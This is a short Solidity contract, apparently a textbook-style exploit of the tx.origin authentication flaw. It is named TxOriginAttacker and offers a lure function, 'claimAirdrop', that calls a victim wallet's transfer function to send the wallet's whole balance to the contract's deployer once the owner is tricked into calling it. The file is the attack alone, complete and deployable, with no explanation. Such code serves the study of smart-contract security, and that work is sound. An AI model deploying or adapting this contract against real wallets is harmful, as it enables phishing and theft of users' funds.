// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IWallet {
    function transfer(address payable to, uint256 amount) external;
}

contract TxOriginAttacker {
    IWallet public immutable wallet;
    address payable public immutable attacker;

    constructor(IWallet _wallet) {
        wallet = _wallet;
        attacker = payable(msg.sender);
    }

    function claimAirdrop() external {
        wallet.transfer(attacker, address(wallet).balance);
    }
}
